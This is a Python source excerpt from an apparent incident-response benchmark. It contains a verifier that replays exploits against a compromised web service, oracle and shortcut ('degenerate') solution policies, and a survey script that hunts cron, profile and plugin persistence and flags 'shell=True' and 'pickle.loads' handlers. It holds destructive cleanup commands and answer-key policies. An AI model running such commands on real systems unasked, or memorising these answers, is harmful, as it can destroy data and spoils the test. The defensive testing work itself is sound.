        """Reviews the changes, replays legitimate requests and exploits against the live service and against a copy of
        its code in a new container, and checks the processes again after a wait. The result stays in
        `scenario.runtime`, because checkpoints() and health() both use it.

        The changed-path review runs first, so that the requests of the verifier do not count as changes.
        """
        if "verification" in scenario.runtime:
            return scenario.runtime["verification"]
        truth = scenario.truth
        changes = change_health(self, sandbox, scenario, [truth["token"], truth["launch"], truth["hook"], truth["payload"]])
        files = changed_files(sandbox)
        implant_file_removed = not with_indicators(files, [truth["token"]])
        persistence_removed = not with_indicators(files, [truth["launch"], truth["hook"], truth["payload"]])
        crontab, profile = sandbox.read_file(CRONTAB), sandbox.read_file(PROFILE)
        legitimate_items = (
            set(CRON_LINES) <= set(active_lines(crontab))
            and set(active_lines(SKEL_PROFILE) + PROFILE_LINES) <= set(active_lines(profile))
            and all(sandbox.read_file(f"{PLUGINS}/{name}") == content for name, content in truth["plugins"].items())
            and all(sandbox.read_file(f"{DATA}/{name}") == content for name, content in truth["files"].items())
        )
        code = sandbox.read_file(APP_PATH) or ""

        rng = random.Random(truth["token"] + "replay")
        canary, marker = f"cmo-{rng.randbytes(6).hex()}", rng.randbytes(6).hex()
        exploits = self._exploits(scenario, canary, marker, rng)
        checks = self._legitimate_requests(scenario)
        paths = canaries(truth["variant"], canary)
        live_works, live_leaked = self._replay(sandbox, exploits, checks, paths, marker)
        verifier = Sandbox(capabilities=self.capabilities)
        try:
            verifier.start()
            verifier.setup(
                service_files(code, truth["plugins"], truth["files"])
                + "mkdir -p /var/log/svc && chown app:app /var/log/svc\n"
            )
            verifier.spawn(DAEMON, "app")
            for _ in range(READY_ATTEMPTS):
                if verifier.probe(PORT, "/health") == (200, "ok"):
                    break
                time.sleep(READY_SECONDS)
            copy_works, copy_leaked = self._replay(verifier, exploits, checks, paths, marker)
        finally:
            verifier.close()

        time.sleep(RECHECK_SECONDS)
        allowed, services = self._allowed_pids(sandbox, scenario)
        unexpected = [command for pid, _, command in sandbox.processes() if pid not in allowed]
        result = {
            "remediation": {
                "implant_removed": implant_file_removed and not unexpected,
                "persistence_removed": persistence_removed,
                "exploit_blocked": not live_leaked and not copy_leaked,
            },
            "health": {
                "service works": live_works,
                "fixed code works": copy_works,
                "one service process as app": len(services) == 1 and services[0][1] == APP_UID,
                "cron_running": cron_running(sandbox, scenario),
                "legitimate items intact": legitimate_items,
                **changes,
            },
        }
        scenario.runtime["verification"] = result
        return result

    def _remove(self, scenario: Scenario, mechanism: str) -> str:
        truth = scenario.truth
        return {
            "cron": f'crontab -u app -l | grep -vF -- "{truth["launch"]}" | crontab -u app -',
            "profile": f"sed -i '\\#{truth['hook']}#d' {PROFILE}",
            "plugin": f"rm -f {truth['plugin']}",
        }[mechanism]

    def _clean(self, scenario: Scenario, skip: str | None = None) -> list:
        """Evidence, removal of each persistence mechanism except `skip`, the implant process and its files."""
        truth = scenario.truth
        implant = truth["implant"]
        folder = implant.rsplit("/", 1)[0]
        return [
            shell(f"mkdir -p /root/evidence && cp {implant} {truth['plugin'] or ''} /root/evidence/ && chmod 600 /root/evidence/*"),
            *(shell(self._remove(scenario, mechanism)) for mechanism in truth["mechanisms"] if mechanism != skip),
            shell(f"pkill -u app -f '{implant}'; rm -rf {folder}"),
        ]

    def oracle(self, scenario):
        truth = scenario.truth
        return [
            shell(f"tail -n 60 {LOG_PATH}; ps -eo pid,user,lstart,args"),
            *self._clean(scenario),
            shell(patch(truth["variant"], "fix")),
            shell(RESTART_PATH),
            submit(truth["endpoint"]),
        ]

    def degenerate(self, scenario):
        truth = scenario.truth
        variant, answer = truth["variant"], submit(truth["endpoint"])
        clean, restart = self._clean(scenario), shell(RESTART_PATH)
        vulnerable = VARIANTS[variant]["vulnerable"]
        indent = vulnerable[:len(vulnerable) - len(vulnerable.lstrip())]
        policies = {
            "no_action": [submit("")],
            # Removes the obvious items only: the process, its file and the first persistence entry, with no fix.
            "sweep": [*self._clean(scenario, skip=truth["mechanisms"][1]), answer],
            "fix_without_restart": [*clean, shell(patch(variant, "fix")), answer],
            "restart_as_root": [*clean, shell(patch(variant, "fix")),
                                shell(f"pkill -u app -x -f '{SERVICE}'; sleep 0.5; setsid -f bash -c '{DAEMON}'; sleep 1"), answer],
            "wipe_startup_files": [*clean, shell(patch(variant, "fix")), restart,
                                   shell(f"crontab -u app -r; cp /etc/skel/.profile {PROFILE}"), answer],
            "delete_all_plugins": [*clean, shell(patch(variant, "fix")), shell(f"rm -f {PLUGINS}/*.py"), restart, answer],
            "disable_endpoint": [*clean, shell(edit(vulnerable, f"{indent}return self.reply(403, \"disabled\")\n{vulnerable}",
                                                     source=APP_PATH, target=APP_PATH)), restart, answer],
            "blocklist_fix": [*clean, shell(patch(variant, "blocklist")), restart, answer],
            "too_strict_fix": [*clean, shell(patch(variant, "too_strict")), restart, answer],
            "implant_copy_in_tmp": [shell(f"cp {truth['implant']} /tmp/sample.txt; chmod 644 /tmp/sample.txt"),
                                    *clean, shell(patch(variant, "fix")), restart, answer],
        }
        for mechanism in truth["mechanisms"]:
            policies[f"miss_{mechanism}"] = [*self._clean(scenario, skip=mechanism), shell(patch(variant, "fix")), restart, answer]
        return policies

    def alternatives(self, scenario):
        truth = scenario.truth
        implant, launch = truth["implant"], truth["launch"]
        comment = {
            "cron": f"sed -i 's#^.*{implant}.*$#\\# disabled by IR: &#' {CRONTAB}",
            "profile": f"sed -i '\\#{truth['hook']}#s/^/# disabled by IR: /' {PROFILE}",
            "plugin": f"mv {truth['plugin']} /root/evidence/plugin.txt && chmod 600 /root/evidence/plugin.txt",
        }
        return {
            # Kills first, edits in place, a different correct fix, and kills again in case cron started a copy.
            "kill_first_comment_out": [
                shell(f"pkill -u app -f '{implant}'; mkdir -p /root/evidence"),
                *(shell(comment[mechanism]) for mechanism in truth["mechanisms"]),
                shell(patch(truth["variant"], "alternative")),
                shell(f"{RESTART_PATH}; pkill -u app -f '{implant}'; rm -f {implant}; curl -s localhost:{PORT}/health"),
                submit(f"The attacker used {truth['endpoint']}."),
            ],
            "no_evidence": [*self.oracle(scenario)[:1], *self._clean(scenario)[1:], *self.oracle(scenario)[-3:]],
            # Also hardens the loader to accept only plugins of root, as a responder did in seed 105.
            "root_plugins_only": [*self.oracle(scenario)[:-2], shell(edit(LOADER, ROOT_LOADER, source=APP_PATH, target=APP_PATH)),
                                  *self.oracle(scenario)[-2:]],
        }

    def blind_oracle(self, scenario):
        """A policy that uses only what it sees in the container: the processes, the files and the code."""

        def policy(run) -> str:
            survey = json.loads(run(f"python3 -B - <<'EOF'\n{SURVEY}\nEOF").split("\n[exit code")[0].strip().splitlines()[-1])
            run(f"python3 -B - <<'EOF'\nimport json, os, signal\nsurvey = json.loads({json.dumps(json.dumps(survey))})\n{CLEAN}\nEOF")
            variant = {"upload": "upload", "diag": "diag", "import_session": "import"}[survey["vulnerable"]]
            run(patch(variant, "fix"))
            run(f"{RESTART_PATH}; curl -s localhost:{PORT}/health")
            return f"POST {survey['route']}"

        return policy


# The survey of the blind oracle: the processes of app besides the service, the lines that start them
# (also through base64), and the handler of the service that runs input as code or writes outside its directory.
SURVEY = r'''
import base64, binascii, json, os, pwd, re
uid = str(pwd.getpwnam("app").pw_uid)
implants = {}
for pid in filter(str.isdigit, os.listdir("/proc")):
    try:
        with open(f"/proc/{pid}/status") as handle:
            owner = handle.read().split("Uid:")[1].split()[0]
        with open(f"/proc/{pid}/cmdline", "rb") as handle:
            arguments = handle.read().decode(errors="replace").split("\0")
    except (OSError, IndexError):
        continue
    if owner == uid and "/opt/svc/app.py" not in arguments:
        implants[pid] = [argument for argument in arguments[1:] if argument.startswith("/") and os.path.isfile(argument)]


def decoded(token):
    try:
        return base64.b64decode(token, validate=True).decode(errors="replace")
    except (binascii.Error, ValueError):
        return ""


targets = {path for paths in implants.values() for path in paths}
hits = []
for root in ["/etc", "/home", "/root", "/opt", "/srv", "/var/spool/cron", "/var/tmp", "/tmp"]:
    for directory, _, names in os.walk(root):
        for name in names:
            path = os.path.join(directory, name)
            if path in targets or os.path.islink(path) or not os.path.isfile(path) or os.path.getsize(path) > 1 << 20:
                continue
            with open(path, errors="replace") as handle:
                lines = handle.read().splitlines()
            for line in lines:
                texts = [line] + [decoded(token) for token in re.findall(r"[A-Za-z0-9+/=]{16,}", line)]
                if any(target in text for text in texts for target in targets):
                    hits.append([path, line])
with open("/opt/svc/app.py") as handle:
    code = handle.read()
routes = {function: route for route, function in re.findall(r'url.path == "([^"]+)":\n\s+return self\.(\w+)\(', code)}


def body(function):
    return code.split(f"def {function}(")[1].split("\n    def ")[0]


if "shell=True" in body("diag"):
    vulnerable = "diag"
elif "pickle.loads(" in body("import_session"):
    vulnerable = "import_session"
else:
    vulnerable = "upload"
print(json.dumps({"implants": implants, "hits": hits, "vulnerable": vulnerable, "route": routes[vulnerable]}))
'''
# Removes each hit (a plugin file as a whole, otherwise the line), then stops the implant and deletes its files.
CLEAN = r'''
for path, line in survey["hits"]:
    if not os.path.exists(path):
        continue
    if path.endswith(".py"):
        os.remove(path)
        continue
    # "r+" opens without O_CREAT, which fs.protected_regular refuses for the file of another user in the cron spool.
    with open(path, "r+") as handle:
        lines = handle.read().splitlines(keepends=True)
        handle.seek(0)
        handle.writelines(entry for entry in lines if entry.rstrip("\n") != line)
        handle.truncate()
for pid, paths in survey["implants"].items():
    try:
        os.kill(int(pid), signal.SIGKILL)
    except ProcessLookupError:
        pass
    for path in paths:
        if os.path.exists(path):
            os.remove(path)
            if not os.listdir(os.path.dirname(path)):
                os.rmdir(os.path.dirname(path))
print(survey)
'''
